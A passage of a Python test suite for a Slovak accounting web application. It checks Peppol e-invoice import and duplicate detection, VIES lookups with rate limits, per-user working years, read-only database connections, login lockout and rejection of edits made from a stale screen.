    srv.box = {"5": x4.decode().replace('encoding="UTF-8"', 'encoding="UTF-16"').encode("utf-16"), "6": b'<?xml version="1.0"?><!--' + b"x" * 4000 + b"-->" + x4[x4.index(b"<Invoice"):]}
    assert take("5")["result"] == "imported" and take("6")["result"] == "duplicate"
    # ostrý účet má vlastné záznamy; späť na skúšobnom platia pôvodné
    f = fv(); C.put(us + "/ipostar", json={"api_key": srv.KEY}); fu = us + f"/documents/{f['id']}"
    assert C.post(fu + "/ipostar", json={}).json()["sent"]["sandbox"] == 1
    srv.sandbox = False; srv.sent.clear(); srv.box = {"1": x1}
    for u in (us, uk):
        assert C.put(u + "/ipostar", json={"api_key": "ipk_ostry_kluc_9999"}).json()["sandbox"] is False
    assert new() == ["1"] and take("1")["result"] == "duplicate"
    assert C.get(fu).json()["ipostar"]["sent"] is None and C.post(fu + "/ipostar", json={}).json()["sent"]["sandbox"] == 0 and C.post(fu + "/unpost").status_code == 409
    assert db.one("SELECT count(*) AS n FROM ipostar_sent WHERE doc_id=?", (f["id"],))["n"] == 2
    # firma bez IČO a DIČ nepreberá nič; faktúra bez čísla odberateľa len vtedy, keď kľúč patrí jednej firme
    n = C.post("/api/v1/companies", json={"name": "Bez čísel", "year": 2026}).json()["id"]; un = f"/api/v1/c/{n}"
    C.put(un + "/ipostar", json={"api_key": "ipk_ostry_kluc_9999"})
    for r in (C.get(un + "/ipostar/inbox"), C.post(un + "/ipostar/take/1")):
        assert r.status_code == 400 and "nemá v Nastaveniach IČO ani DIČ" in r.json()["detail"]
    import re
    anon = lambda x, no: re.sub(rb"(<cac:AccountingCustomerParty>.*?)</cac:AccountingCustomerParty>", lambda m: re.sub(rb"<cbc:(EndpointID|CompanyID)[^>]*>[^<]*</cbc:\1>", b"", m[1]) + b"</cac:AccountingCustomerParty>", x, flags=re.S).replace(b"<cbc:ID>2026", b"<cbc:ID>" + no)
    srv.box = {"7": anon(x1, b"77")}
    r = take("7"); assert r["result"] == "unknown_buyer" and r["customer"] == "Odberateľ siete, a. s." and new() == ["7"]
    C.delete(us + "/ipostar"); C.delete(un + "/ipostar")
    assert take("7")["result"] == "imported"                                                            # kľúč už používa len táto firma
    # tá istá faktúra zapísaná ručne - inak napísané číslo, dodávateľ len menom alebo s medzerou v IČ DPH
    num = __import__("app.peppol", fromlist=["x"]).parse(x1)["number"]
    for i, sup in enumerate(({"name": "DODÁVATEĽ NI6, s.r.o."}, {"name": "Úplne iný názov", "ic_dph": "SK 2021000006"}, {"name": "Tretí", "ico": "51000006"})):
        no = f"F{i}/{num}".encode()
        m = C.post(uk + "/documents", json={"kind": "FP", "partner": sup, "date_issue": "2026-12-10", "date_tax": "2026-12-10", "ext_number": f"f{i}-{num}", "post": True, "lines": [{"account": "518", "base": 100, "vat_code": "N23"}]}).json()
        srv.box[f"8{i}"] = x1.replace(f"<cbc:ID>{num}<".encode(), b"<cbc:ID>" + no + b"<")
        r = take(f"8{i}")
        assert r["result"] == "imported" and m["number"] in r["flags"][0], (sup, r)
        got = C.get(uk + f"/documents/{r['id']}").json()
        assert m["number"] in got["ai_note"] and got["ai_conf"] <= 0.5 and got["status"] == "proposed"
        # opačné poradie: ručný zápis po elektronickej faktúre sa opýta
        assert "needs_confirm" in C.post(uk + "/documents", json={"kind": "FP", "partner": sup, "date_issue": "2026-12-10", "date_tax": "2026-12-10", "ext_number": f"F{i} {num}", "lines": [{"account": "518", "base": 100}]}).json()
    assert not [p for p in C.post(uk + "/documents-bulk/post", json={"date_to": "2026-12-31"}).json()["posted"] if p == got["number"]]    # hromadné schválenie ju preskočí
    from app import checks
    ck = next(x for x in checks.period_end(db.one("SELECT * FROM companies WHERE id=?", (k,)), "2026-12")["checks"] if x["code"] == "dup_invoice")
    assert ck["level"] == "err" and ck["count"] == 3
    _postar_clean()


def test_ipostar_old_tables_get_the_account_kind_into_their_key(tmp_path):
    """databáza zo staršej verzie - tabuľky sa prestavajú, riadky ostanú a druhý štart nič nezmení."""
    import subprocess, sys, sqlite3
    env = {**os.environ, "DENNIK_DATA": str(tmp_path)}
    run = lambda: subprocess.run([sys.executable, "-c", "from app import db; db.init()"], cwd=ROOT, env=env, check=True, capture_output=True)
    run(); con = sqlite3.connect(tmp_path / "dennik.sqlite")
    con.executescript("""DROP TABLE ipostar_seen; DROP TABLE ipostar_sent;
        CREATE TABLE ipostar_seen (company_id INTEGER NOT NULL, remote_id TEXT NOT NULL, doc_id INTEGER, result TEXT, ts TEXT DEFAULT CURRENT_TIMESTAMP, PRIMARY KEY (company_id, remote_id));
        CREATE TABLE ipostar_sent (company_id INTEGER NOT NULL, doc_id INTEGER NOT NULL, remote_id TEXT, status TEXT, error TEXT, mls_status TEXT, sandbox INTEGER, sent_at TEXT, checked_at TEXT, sent_by TEXT, PRIMARY KEY (company_id, doc_id));
        INSERT INTO ipostar_links(company_id, api_key, sandbox) VALUES (1, 'x', 1);
        INSERT INTO ipostar_seen(company_id, remote_id, doc_id, result) VALUES (1, '5', 9, 'imported'), (2, '5', 8, 'imported');
        INSERT INTO ipostar_sent(company_id, doc_id, remote_id, status, sandbox, sent_by) VALUES (1, 3, '70', 'SENT', 1, 'A'), (2, 4, '71', 'SENT', NULL, 'B');""")
    con.close(); run(); run(); con = sqlite3.connect(tmp_path / "dennik.sqlite")
    assert con.execute("SELECT company_id, remote_id, doc_id, sandbox FROM ipostar_seen ORDER BY 1").fetchall() == [(1, "5", 9, 1), (2, "5", 8, 0)]
    assert con.execute("SELECT doc_id, remote_id, sandbox, sent_by FROM ipostar_sent ORDER BY 1").fetchall() == [(3, "70", 1, "A"), (4, "71", 0, "B")]
    con.execute("INSERT INTO ipostar_seen(company_id, remote_id, sandbox) VALUES (1, '5', 0)"); con.close()


def test_vies_unknown_answer_is_not_invalid_and_lookup_is_limited(monkeypatch):
    """neplatné IČ DPH je len to, o ktorom to VIES výslovne povie; iná odpoveď nezmení skoršie potvrdenie.
    To isté IČO sa registrov nepýta dvakrát a prihlásený používateľ má strop hľadaní."""
    from app import registers
    ans, n = {}, []
    monkeypatch.setattr(registers, "_get", lambda url, timeout=20: (n.append(url), ans["v"])[1])
    for v, want in (({"isValid": True, "userError": "VALID"}, True), ({"isValid": True}, True), ({"isValid": False, "userError": "INVALID"}, False), ({"isValid": False}, False), ({}, None), ({"userError": "INVALID"}, None),
                    ({"isValid": "false"}, None), ({"isValid": False, "userError": "MS_UNAVAILABLE"}, None), ({"actionSucceed": False, "errorWrappers": [{"error": "MS_MAX_CONCURRENT_REQ"}]}, None)):
        ans["v"] = v; r = registers.vies("SK2020123456"); assert r["valid"] is want and bool(r["error"]) == (want is None), (v, r)
    assert "MS_MAX_CONCURRENT_REQ" in r["error"]
    c = C.post("/api/v1/companies", json={"name": "VIES NI15", "year": 2026}).json()["id"]; u = f"/api/v1/c/{c}"
    p = C.post(u + "/partners", json={"name": "Partner VIES", "ic_dph": "SK2020123456"}).json()["id"]
    ans["v"] = {"isValid": True, "userError": "VALID", "name": "Potvrdený", "requestDate": "2026-12-01"}
    assert C.post(u + f"/partners/{p}/vies").json()["partner"]["vies_valid"] == 1
    ans["v"] = {}
    q = C.post(u + f"/partners/{p}/vies").json(); assert q["valid"] is None and (q["partner"]["vies_valid"], q["partner"]["vies_checked"], q["partner"]["vies_name"]) == (1, "2026-12-01", "Potvrdený")
    # register, ktorý odpovie zoznamom alebo ničím, je chyba s textom, nie pád
    monkeypatch.undo()
    class R:
        def __init__(self, b): self.b = b
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def read(self): return self.b
    for b in (b"[]", b"null", b"<html>", b""):
        monkeypatch.setattr(registers.urllib.request, "urlopen", lambda *a, **k: R(b)); assert registers.vies("SK2020123456")["valid"] is None and registers.by_ico("44556677")["error"]
    # vyrovnávacia pamäť a strop
    def reg(url, timeout=20):
        n.append(url)
        return {"results": [{"fullNames": [{"value": "Firma"}]}]} if "statistics" in url else {"id": [1]} if "uctovne-jednotky" in url else {"dic": "2099123400"} if "uctovna-jednotka" in url else ans["v"]
    monkeypatch.setattr(registers, "_get", reg); registers._cache.clear(); registers._calls.clear(); n.clear()
    ans["v"] = {}
    assert C.get("/api/v1/lookup/ico/44556677").json()["vat"] == "unknown" and len(n) == 4
    ans["v"] = {"isValid": True, "userError": "VALID"}
    assert C.get("/api/v1/lookup/ico/44556677").json()["vat"] == "valid" and len(n) == 8       # výpadok VIES sa neodložil
    assert C.get("/api/v1/lookup/ico/44 55 66 77").json()["vat"] == "valid" and len(n) == 8     # druhý raz bez volania
    try:
        admin, s = _with_users({"owner": c, "accountant": c})
        codes = [s["owner"].get(f"/api/v1/lookup/ico/{10000000 + i}").status_code for i in range(registers.LIMIT + 1)]
        assert codes == [200] * registers.LIMIT + [429]
        r = s["owner"].get("/api/v1/lookup/vies/SK2020123456"); assert r.status_code == 429 and "Priveľa" in r.json()["detail"]
        assert s["owner"].get("/api/v1/lookup/ico/10000003").status_code == 200 and s["accountant"].get("/api/v1/lookup/ico/20000000").status_code == 200
        for _ in range(4): registers._busy.acquire()
        r = s["accountant"].get("/api/v1/lookup/ico/20000001"); assert r.status_code == 429 and "vyťažené" in r.json()["detail"]
        for _ in range(4): registers._busy.release()
    finally:
        _no_users(); registers._cache.clear(); registers._calls.clear()


def test_peppol_xml_prices_quantities_discount_and_non_payer():
    """cena s viac desatinnými miestami, veľké množstvo bez exponentu, zľava ako záporné množstvo (BR-27), neplatiteľ bez IČ DPH
    odberateľa (BR-O-02), faktúra bez bankového účtu bez platobných údajov (BR-50)."""
    import re
    c, u, fv = _postar_firm("Peppol NI13 s. r. o.")
    L = lambda **k: {"text": "Služba", "unit": "ks", "vat_code": "V23", "account": "602", **k}
    d = fv(lines=[L(qty=1000, price=0.0334), L(qty=7, price=1.115), L(qty=1234.567, price=10), L(qty=1234567, price=0.01), L(qty=1, price=-50)])
    x = C.get(u + f"/documents/{d['id']}/peppol.xml").text
    g = lambda tag: re.findall(rf"<cbc:{tag}[^>]*>([^<]+)<", x)
    qty, price, net = g("InvoicedQuantity"), g("PriceAmount"), g("LineExtensionAmount")[1:]
    assert qty == ["1000", "7", "1234.567", "1234567", "-1"] and price == ["0.0334", "1.115", "10.00", "0.01", "50.00"]
    assert all(abs(float(a) * float(b) - float(n)) <= 0.02 for a, b, n in zip(qty, price, net)) and g("PayableAmount") == [f"{d['total']:.2f}"] and "PaymentMeans" in x
    n, un, fn = _postar_firm("Neplatiteľ NI13", vat_payer=0, ic_dph=None, iban=None)
    d = fn(lines=[{"text": "Služba", "qty": 1, "price": 100}])
    x = C.get(un + f"/documents/{d['id']}/peppol.xml").text
    assert "PartyTaxScheme" not in x and "PaymentMeans" not in x and 'schemeID="0245">2020123456' in x and x.count("<cbc:ID>O</cbc:ID>") == 2


def test_cc1_each_user_has_an_own_working_year():
    """Pracovný rok je vlastný pre používateľa a firmu. Požiadavka nesie rok obrazovky (X-Year, v odkaze x_year),
    bez neho platí rok zvolený používateľom, potom rok firmy; prepnutie roka kolegu nezmení nič."""
    from app import db
    c = C.post("/api/v1/companies", json={"name": "Dva roky s. r. o.", "ico": "11112222", "dic": "2020111222", "year": 2026, "nace": "62.02.0"}).json()["id"]; u = f"/api/v1/c/{c}"
    for d, amt in (("2026-12-30", 50000), ("2027-01-05", 90000)):
        assert C.post(u + "/entries", json={"date": d, "md": "221", "d": "602", "amount": amt, "text": "výnos"}).status_code == 200
    # režim jedného používateľa: rok firmy, vlastný rok neexistuje
    assert C.put(u + "/my-year", json={"year": 2027}).status_code == 400
    assert C.patch(u, json={"year": 2027}).json()["year"] == 2027 and C.get(u + "/lookups").json()["company"]["year"] == 2027
    assert C.patch(u, json={"year": 2026}).json()["year"] == 2026
    key = C.post("/api/v1/api-keys", json={"name": "rok", "role": "full", "company_id": c}).json()["key"]
    try:
        admin, s = _with_users({"accountant": c, "junior": c, "readonly": c, "owner": c}); a, b = admin, s["accountant"]
        yr = lambda who, **h: who.get(u + "/lookups", headers=h).json()["company"]["year"]
        now = __import__("datetime").date.today().year          # klient a čitateľ bez voľby majú kalendárny rok
        assert {yr(x) for x in (a, b, s["junior"])} == {2026} and yr(s["owner"]) == yr(s["readonly"]) == now
        assert a.put(u + "/my-year", json={"year": 2027}).json() == {"year": 2027}
        assert yr(a) == 2027 and yr(b) == yr(s["junior"]) == 2026 and yr(s["owner"]) == now and yr(TestClient(app), **{"x-api-key": key}) == 2026
        assert {x["id"]: x["year"] for x in a.get("/api/v1/overview").json()}[c] == 2027 and {x["id"]: x["year"] for x in b.get("/api/v1/overview").json()}[c] == 2026
        name = lambda who, path, **h: who.get(u + path, headers=h).headers["content-disposition"]
        for path in ("/export/hk.xlsx", "/export/uz.xml?signer=x", "/export/statements.xlsx", "/export/chart.xlsx"):
            ra, rb = a.get(u + path), b.get(u + path)
            assert ra.status_code == rb.status_code == 200, (path, ra.text[:200])
            assert "2027" in ra.headers["content-disposition"] and "2026" in rb.headers["content-disposition"] and "2027" not in rb.headers["content-disposition"], path
        # rok obrazovky má prednosť pred zvoleným rokom (druhá záložka toho istého používateľa), odkaz ho nesie v adrese
        assert "2026" in name(a, "/export/hk.xlsx", **{"x-year": "2026"}) and "2026" in name(a, "/export/hk.xlsx?x_year=2026")
        assert a.get(u + "/export/hk.xlsx", headers={"x-year": "20x6"}).status_code == 400
        assert a.get(u + "/reports/trial-balance", headers={"x-year": "2026"}).json()["rows"] != a.get(u + "/reports/trial-balance").json()["rows"]
        # zaúčtovanie dane z príjmov ide do roka toho, kto stlačil tlačidlo
        ta, tb = a.post(u + "/year-close/income-tax"), b.post(u + "/year-close/income-tax")
        assert ta.status_code == tb.status_code == 200, (ta.text, tb.text)
        assert (ta.json()["date_tax"], tb.json()["date_tax"]) == ("2027-12-31", "2026-12-31") and ta.json()["total"] != tb.json()["total"]
        # rok firmy sa mení len výslovne, bez vplyvu na zvolený rok; návrhár a čitateľ si vlastný rok smú zvoliť, klient nie
        assert b.put(u + "/my-year", json={"year": 2026}).status_code == 200 and a.patch(u, json={"year": 2027}).json()["year"] == 2027
        assert yr(b) == 2026 and yr(s["owner"]) == now and a.get(u + "/lookups").json()["company"]["company_year"] == 2027
        assert '"year"' not in (db.one("SELECT detail FROM audit WHERE company_id=? AND action='update' AND obj='company' ORDER BY id DESC LIMIT 1", (c,))["detail"] if a.patch(u, json={"phone": "1"}).status_code == 200 else '"year"')
        assert s["junior"].put(u + "/my-year", json={"year": 2026}).status_code == s["readonly"].put(u + "/my-year", json={"year": 2026}).status_code == 200
        assert s["owner"].put(u + "/my-year", json={"year": 2026}).status_code == 403 and a.put(u + "/my-year", json={"year": 1}).status_code == 400
        # čítanie dokladov na pozadí: rozsah rokov, v ktorých sa pracuje
        from app import auth
        assert auth.years_open(db.one("SELECT * FROM companies WHERE id=?", (c,)), 2026) == (2026, 2027)
    finally:
        _no_users()


def test_cc3_cc12_reading_sees_only_committed_data_and_never_writes(monkeypatch):
    """požiadavka, ktorá číta, má vlastné spojenie len na čítanie a jeden potvrdený stav; kurzy stiahnuté pri čítaní sa
    zapíšu krátkou transakciou pod zámkom zápisov a hneď potvrdia, takže nič nevisí na spoločnom spojení."""
    import sqlite3, threading, io as _io
    import pytest
    from app import db, fx
    c = C.post("/api/v1/companies", json={"name": "Čítanie CC3", "year": 2026}).json()["id"]; u = f"/api/v1/c/{c}"
    names = lambda: [p["name"] for p in C.get(u + "/lookups").json()["partners"]]
    db.insert("partners", {"company_id": c, "name": "Nepotvrdený"})
    assert db.one("SELECT count(*) AS n FROM partners WHERE company_id=?", (c,))["n"] == 1 and names() == []      # zápis inej požiadavky pred potvrdením
    db.rollback()
    db.insert("partners", {"company_id": c, "name": "Potvrdený"}); db.commit()
    assert names() == ["Potvrdený"]
    # čítajúca požiadavka nič nezapíše ani nepotvrdí cudziu transakciu; celá vidí jeden stav
    with db.reading():
        assert db.one("SELECT count(*) AS n FROM partners WHERE company_id=?", (c,))["n"] == 1
        with pytest.raises(sqlite3.OperationalError):
            db.run("UPDATE partners SET name='x' WHERE company_id=?", (c,))
        t = threading.Thread(target=lambda: (db.insert("partners", {"company_id": c, "name": "Neskorší"}), db.commit())); t.start(); t.join()
        assert db.one("SELECT count(*) AS n FROM partners WHERE company_id=?", (c,))["n"] == 1
    assert names() == ["Neskorší", "Potvrdený"]
    db.insert("partners", {"company_id": c, "name": "Visí"})
    with db.reading():
        db.commit()
    db.rollback(); assert "Visí" not in names()
    # GET, ktorý si stiahne kurz: jedno stiahnutie, zápis potvrdený, druhé spojenie (tools/admin.py) môže hneď písať
    n = []
    class R:
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def read(self): return b"CURRENCY,TIME_PERIOD,OBS_VALUE\nSEK,2026-01-08,11.10\nSEK,2026-01-09,11.20\n"
    monkeypatch.setattr(fx.urllib.request, "urlopen", lambda *a, **k: (n.append(1), R())[1])
    r = C.get("/api/v1/fx/rate?currency=SEK&date=2026-01-09&day_before=0")
    assert r.status_code == 200 and r.json()["rate"] == 11.2 and r.json()["source"] == "ECB", r.text
    assert C.get("/api/v1/fx/rate?currency=SEK&date=2026-01-09&day_before=0").json()["rate"] == 11.2 and len(n) == 1
    out = sqlite3.connect(db.DB_PATH, timeout=1); out.execute("BEGIN IMMEDIATE")
    assert out.execute("SELECT rate FROM fx_rates WHERE currency='SEK' ORDER BY date").fetchall() == [(11.1,), (11.2,)]
    out.rollback(); out.close(); assert not db.write_lock.locked()
    # ručne zadaný kurz má prednosť pred stiahnutým
    assert C.post("/api/v1/fx/rates", json={"date": "2026-01-09", "currency": "SEK", "rate": 11.5}).status_code == 200
    assert C.get("/api/v1/fx/rate?currency=SEK&date=2026-01-09&day_before=0").json()["rate"] == 11.5


def test_cc13_password_is_checked_before_the_write_lock(monkeypatch):
    """scrypt pri prihlásení a zmene hesla beží mimo zámku zápisov; zámka po zlých heslách, zlé heslo aj zmena hesla fungujú ako predtým."""
    from app import auth, db
    real, under = auth.hashlib.scrypt, []
    c = C.post("/api/v1/companies", json={"name": "Heslá CC13", "year": 2026}).json()["id"]
    try:
        admin, s = _with_users({"accountant": c})
        monkeypatch.setattr(auth.hashlib, "scrypt", lambda *a, **k: (under.append(db.write_lock.locked()), real(*a, **k))[1])
        x = client()
        assert x.post("/api/v1/login", json={"login": "u-accountant", "password": "zle"}).status_code == 401
        assert x.post("/api/v1/login", json={"login": "nikto", "password": "zle"}).status_code == 401
        assert x.post("/api/v1/login", json={"login": "U-Accountant ", "password": "heslo-dlhe-123"}).status_code == 200
        assert x.post("/api/v1/me/password", json={"old": "zle", "new": "nove-heslo-456"}).status_code == 403
        assert x.post("/api/v1/me/password", json={"old": "heslo-dlhe-123", "new": "kratke"}).status_code == 400
        assert x.post("/api/v1/me/password", json={"old": "heslo-dlhe-123", "new": "nove-heslo-456"}).status_code == 200
        assert under and not any(under), under
        assert x.get(f"/api/v1/c/{c}/lookups").status_code == 200 and s["accountant"].get(f"/api/v1/c/{c}/lookups").status_code == 401      # ostatné zariadenia odhlásené
        y = client()
        assert y.post("/api/v1/login", json={"login": "u-accountant", "password": "heslo-dlhe-123"}).status_code == 401
        assert y.post("/api/v1/login", json={"login": "u-accountant", "password": "nove-heslo-456"}).status_code == 200
        for body in ("[]", "{", '{"login": 5, "password": ["a"]}'):
            assert y.post("/api/v1/login", content=body, headers={"content-type": "application/json"}).status_code in (401, 422), body
        # po ôsmom zlom hesle odmietne ďalší pokus ešte pred výpočtom, aj so správnym heslom
        codes = [y.post("/api/v1/login", json={"login": "u-accountant", "password": "zle"}).status_code for _ in range(8)]; n = len(under)
        r = y.post("/api/v1/login", json={"login": "u-accountant", "password": "nove-heslo-456"})
        assert codes[0] == 401 and r.status_code == 429 and "15 minút" in r.json()["detail"] and len(under) == n and not any(under)
    finally:
        _no_users(); db.run("DELETE FROM audit WHERE action='login-refused'"); db.commit()


def test_cc2_cc4_change_from_a_stale_screen_is_refused():
    """zmena, schválenie aj zmazanie nesú počítadlo zmien záznamu z obrazovky (X-Ver); keď ho medzitým zmenil kolega, odpoveď 409
    povie kto a kedy a nič sa nezapíše. Bez počítadla (kľúče API, staré záložky) platí to, čo doteraz."""
    from app import db
    c = C.post("/api/v1/companies", json={"name": "Počítadlo CC2", "year": 2026, "ico": "11112222", "iban": "SK3112000000198742637541"}).json()["id"]; u = f"/api/v1/c/{c}"
    try:
        admin, s = _with_users({"accountant": c, "junior": c, "owner": c}); a, b = admin, s["accountant"]
        def stale(r, who="Správca"):
            assert r.status_code == 409, (r.status_code, r.text); x = r.json()
            assert x["conflict"]["who"] == who and x["conflict"]["at"].endswith("Z") and who in x["detail"] and "Nič sa neuložilo" in x["detail"], x
        V = lambda o, **k: {"x-ver": str(o["ver"]), **{k_.replace("_", "-"): str(v) for k_, v in k.items()}}
        # partner: IBAN kolegu sa neprepíše starým; bez počítadla ako doteraz; uloženie bez skutočnej zmeny počítadlo nedvíha
        p = b.post(u + "/partners", json={"name": "Dodávateľ", "iban": "SK3112000000198742637541"}).json(); pu = u + f"/partners/{p['id']}"
        n = a.patch(pu, json={"iban": "SK6807200002891987426353"}, headers=V(p)); assert n.status_code == 200 and n.json()["ver"] == p["ver"] + 1
        stale(b.patch(pu, json={"email": "x@y.example.sk", "iban": p["iban"]}, headers=V(p)))
        cur = db.one("SELECT * FROM partners WHERE id=?", (p["id"],)); assert cur["iban"].startswith("SK68") and not cur["email"]
        assert b.patch(pu, json={"email": "x@y.example.sk"}, headers=V(n.json())).status_code == 200 and a.patch(pu, json={"note": "bez počítadla", "ver": 99}).json()["ver"] == cur["ver"] + 2
        same = a.patch(pu, json={"note": "bez počítadla"}).json(); assert same["ver"] == cur["ver"] + 2
        db.run("UPDATE partners SET vies_valid=1, vies_checked='2026-12-01' WHERE id=?", (p["id"],)); db.commit()
        assert db.one("SELECT ver FROM partners WHERE id=?", (p["id"],))["ver"] == cur["ver"] + 2                   # overenie VIES nie je zmena karty
        # firma: prepnutie roka ani zámok nie sú zmena údajov firmy
        f = b.get(u + "/lookups").json()["company"]
        assert a.patch(u, json={"year": 2027}).status_code == a.patch(u, json={"locked_until": "2025-12-31"}).status_code == 200
        assert b.patch(u, json={"phone": "1"}, headers=V(f)).status_code == 200; stale(a.patch(u, json={"phone": "2"}, headers=V(f)), "accountant")
        # doklad: schváli sa len to, čo používateľ videl (riadok zmenený, pridaný, zmazaný, hlavička)
        def fp(ext): return b.post(u + "/documents", json={"kind": "FP", "partner_id": p["id"], "ext_number": ext, "date_issue": "2026-12-01", "lines": [{"account": "518", "base": 100, "vat_code": "N23"}]}).json()
        changes = [lambda d: a.patch(u + f"/entries/{d['entries'][0]['id']}", json={"amount": 9999}), lambda d: a.delete(u + f"/entries/{d['entries'][0]['id']}"),
                   lambda d: a.post(u + "/entries", json={"doc_id": d["id"], "date": "2026-12-01", "md": "518", "d": "321", "amount": 5, "partner_id": p["id"]}), lambda d: a.patch(u + f"/documents/{d['id']}", json={"date_due": "2027-01-31"})]
        for i, ch in enumerate(changes):
            d = fp(f"77{i}"); du = u + f"/documents/{d['id']}"; assert ch(d).status_code == 200
            stale(b.post(du + "/post", json={"force": True}, headers=V(d))); stale(b.patch(du, json={"text": "x", "date_due": d["date_due"]}, headers=V(d))); stale(b.delete(du, headers=V(d)))
            now = b.get(du).json(); assert now["status"] == "proposed"
            assert b.post(du + "/post", json={"force": True}, headers=V(now)).json()["status"] == "posted"
        # pane otvorený ako návrh, kolega doklad schváli; oprava riadka z náhľadu sa odmietne podľa riadka aj podľa dokladu
        d = fp("780"); du = u + f"/documents/{d['id']}"; e = d["entries"][0]; eu = u + f"/entries/{e['id']}"
        assert a.post(du + "/post", json={}).json()["status"] == "posted"
        stale(b.patch(eu, json={"md": "501"}, headers=V(e, x_doc_ver=d["ver"]))); assert b.get(du).json()["entries"][0]["md"] == "518"
        # zmena iného riadka toho istého dokladu: náhľad (X-Doc-Ver) ju zbadá, denník (len X-Ver riadka) ide ďalej
        d = fp("781"); r0, r1 = d["entries"][:2]; assert a.patch(u + f"/entries/{r1['id']}", json={"text": "iný"}).status_code == 200
        stale(b.patch(u + f"/entries/{r0['id']}", json={"text": "môj"}, headers=V(r0, x_doc_ver=d["ver"])))
        ok = b.patch(u + f"/entries/{r0['id']}", json={"text": "môj"}, headers=V(r0)).json(); assert ok["ver"] == r0["ver"] + 1 and (ok["doc_was"], ok["doc_ver"]) == (d["ver"] + 1, d["ver"] + 2)
        stale(a.delete(u + f"/entries/{r0['id']}", headers=V(r0)), "accountant")
        # vlastné zmeny za sebou: počítadlo z odpovede stačí, aj pri schválení
        now = b.get(u + f"/documents/{d['id']}").json(); r = now["entries"][0]; dv, rv = now["ver"], r["ver"]
        for t in ("a", "b"):
            x = b.patch(u + f"/entries/{r['id']}", json={"text": t}, headers={"x-ver": str(rv), "x-doc-ver": str(dv)}).json(); rv, dv = x["ver"], x["doc_ver"]
        assert b.post(u + f"/documents/{d['id']}/post", json={}, headers={"x-ver": str(dv)}).json()["status"] == "posted"
        # hromadné schválenie: zmenený doklad sa preskočí
        d1, d2 = fp("782"), fp("783"); assert a.patch(u + f"/entries/{d1['entries'][0]['id']}", json={"text": "zmena"}).status_code == 200
        r = b.post(u + "/documents-bulk/post", json={"ids": [d1["id"], d2["id"]], "vers": {str(x["id"]): x["ver"] for x in (d1, d2)}}).json()
        assert r["posted"] == [d2["number"]] and "medzitým" in r["skipped"][0]["reason"]
        # vystavená faktúra: kolega zvýšil cenu, vystaviť zo starého formulára sa nedá; klient nevidí meno účtovníka
        L = lambda price: {"kind": "FV", "partner_id": p["id"], "date_issue": "2026-12-01", "date_tax": "2026-12-01", "lines": [{"text": "Práca", "qty": 1, "price": price, "vat_code": "V23"}]}
        i = b.post(u + "/invoices", json={**L(50), "post": False}).json(); iu = u + f"/invoices/{i['id']}"
        assert a.put(iu, json={**L(80), "post": False}, headers=V(i)).status_code == 200
        stale(b.put(iu, json={**L(50), "post": True}, headers=V(i))); stale(s["owner"].put(iu, json={**L(50), "post": True}, headers=V(i)), "účtovník")
        assert b.get(u + f"/documents/{i['id']}").json()["status"] != "posted" and s["owner"].get(u + f"/documents/{i['id']}").json()["ver"] > i["ver"]
        # majetok, vozidlo, poznámky, zmluva
        g = b.post(u + "/assets", json={"name": "Stroj", "account": "022", "dep_account": "082", "date_in": "2026-01-01", "cost": 5000, "acc_months": 48, "tax_group": 2}).json(); g = b.get(u + f"/assets/{(g.get('asset') or g)['id']}").json()["asset"]
        assert a.patch(u + f"/assets/{g['id']}", json={"name": "Stroj 2"}, headers=V(g)).status_code == 200; stale(b.patch(u + f"/assets/{g['id']}", json={"note": "x"}, headers=V(g)))
        nt = b.get(u + "/notes?year=2026").json(); q = {"year": 2026, "answers": {"employees": "2"}}
        assert a.put(u + "/notes", json=q, headers={**V(nt), "x-year": "2026"}).status_code == 200; stale(b.put(u + "/notes", json=q, headers={**V(nt), "x-year": "2026"}))
        sc = b.post(u + "/schedules", json={"kind": "op_lease", "name": "Nájom", "partner_id": p["id"], "params": {"monthly": 100, "n": 6, "first_due": "2026-12-01"}})
        if True:
            assert sc.status_code == 200, sc.text
            z = b.get(u + f"/schedules/{sc.json()['id']}").json(); db.run("UPDATE schedules SET name='Iný' WHERE id=?", (z["id"],)); db.commit()
            assert b.delete(u + f"/schedules/{z['id']}", headers=V(z)).status_code == 409
    finally:
        _no_users()


def test_cc5_second_payment_of_a_paid_invoice_asks():
    """ďalšia platba na faktúru, ktorú už uhradila iná platba (aj neschválená), sa spáruje len po otázke; čiastočné úhrady sa nepýtajú."""
    c = C.post("/api/v1/companies", json={"name": "Dve platby CC5", "year": 2026}).json()["id"]; u = f"/api/v1/c/{c}"
    p = C.post(u + "/partners", json={"name": "Odberateľ"}).json()["id"]
    fv = C.post(u + "/documents", json={"kind": "FV", "partner_id": p, "ext_number": "500", "vs": "500", "date_issue": "2026-12-01", "lines": [{"account": "602", "base": 123}], "post": True}).json(); assert fv["status"] == "posted", fv
    pay = lambda amt, **k: C.post(u + "/entries", json={"date": "2026-12-05", "md": "221", "d": "395", "amount": amt, "text": "platba", **k}).json()
    pair = lambda e, **k: C.patch(u + f"/entries/{e['id']}", json={"d": "311", "partner_id": p, "ref": "500", **k}).json()
    bal = lambda: sum(i["balance"] for i in C.get(u + "/reports/open-items").json() if i["partner_id"] == p)
    a, b = pay(123), pay(123)
    assert "needs_confirm" not in pair(a) and bal() == 0
    q = pair(b)["needs_confirm"]; assert fv["number"] in q and a["doc_number"] in q and "123.00 z 123.00" in q and bal() == 0
    assert C.get(u + "/journal?doc_id=" + str(b["doc_id"])).json()[0]["d"] == "395"                 # nič sa nezapísalo
    q = C.post(u + "/entries", json={"date": "2026-12-05", "md": "221", "d": "311", "amount": 10, "partner_id": p, "ref": "500"}).json(); assert "needs_confirm" in q
    q = C.post(u + "/documents", json={"kind": "PD", "date_issue": "2026-12-06", "partner_id": p, "money": {"account": "211", "lines": [{"account": "311", "in": 123, "vs": "500"}]}, "post": True}).json(); assert "needs_confirm" in q
    assert pair(b, force=True)["ref"] == "500" and bal() == -123
    assert "needs_confirm" not in C.patch(u + f"/entries/{b['id']}", json={"text": "oprava textu", "ref": "500"}).json()      # nezmenené párovanie sa nepýta znova
    # čiastočné úhrady a dobropis
    fp = C.post(u + "/documents", json={"kind": "FP", "partner_id": p, "ext_number": "77", "date_issue": "2026-12-01", "lines": [{"account": "518", "base": 200}], "post": True}).json(); assert fp["status"] == "posted"
    out = lambda amt, **k: C.post(u + "/entries", json={"date": "2026-12-05", "md": "321", "d": "221", "amount": amt, "partner_id": p, "ref": "77", **k}).json()
    assert "id" in out(50) and "id" in out(150) and "needs_confirm" in out(1) and "id" in out(1, force=True)
